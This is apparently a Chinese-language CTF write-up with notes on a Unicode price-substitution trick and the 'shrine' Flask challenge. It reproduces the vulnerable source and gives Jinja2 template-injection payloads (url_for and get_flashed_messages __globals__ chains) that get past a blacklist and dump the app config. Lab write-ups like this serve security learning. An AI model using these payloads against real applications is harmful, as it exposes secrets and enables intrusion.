# python利用




# unicode安全编码

提示UTF-8很重要
这里需要了解下UTF-8是什么类型编码
得到思路，利用Unicode字符中的一些特殊字符来代替输入的价格，从而得到flag

https://www.compart.com/en/unicode/
这个网站有很全的Unicode字符

找寻指代thousand的Unicode字符


# shrine的ssti模板注入

import flask
import os 
app = flask.Flask(__name__) 
app.config['FLAG'] = os.environ.pop('FLAG')
@ app.route('/') 
def index(): 
  return open(__file__).read()
@ app.route('/shrine/') 
def shrine(shrine): 
  def safe_jinja(s): 
    s = s.replace('(', '').replace(')', '') 
    blacklist = ['config', 'self']
	return ''.join(['{{% set {}=None%}}'.format(c) //此处为注入点
                for c in blacklist]) + s
					return flask.render_template_string(safe_jinja(shrine)) 
  if __name__ == '__main__': 
    app.run(debug = True)
    
    看到flask，想到模板注入
    
    注入检测工具
可以这样测试：
http://2c3c3549-cb23-40ab-a3aa-018f28450e15.node4.buuoj.cn:81/shrine/{{1+1}}

返回2
app.config['FLAG'] = os.environ.pop('FLAG')

注册了一个名为FLAG的config，猜测这就是flag，如果没有过滤可以直接{undefined{config}}即可查看所有app.config内容，但是这题设了黑名单[‘config’,‘self’]并且过滤了括号

return ''.join(['{{% set {}=None%}}'.format(c) for c in blacklist]) + s

上面这行代码把黑名单的东西遍历并设为空，例如：

/shrine/{{config}}

不过python还有一些内置函数，比如url_for和get_flashed_messages

1、/shrine/{{url_for.__globals__}}
看到current_app意思应该是当前app，那我们就当前app下的config：

/shrine/{{url_for.__globals__['current_app'].config}}

2、get_flashed_messages

返回之前在Flask中通过 flash() 传入的闪现信息列表。把字符串对象表示的消息加入到一个消息队列中，然后通过调用 get_flashed_messages() 方法取出(闪现信息只能取出一次，取出后闪现信息会被清空)。

同理

/shrine/{{get_flashed_messages.__globals__['current_app'].config}}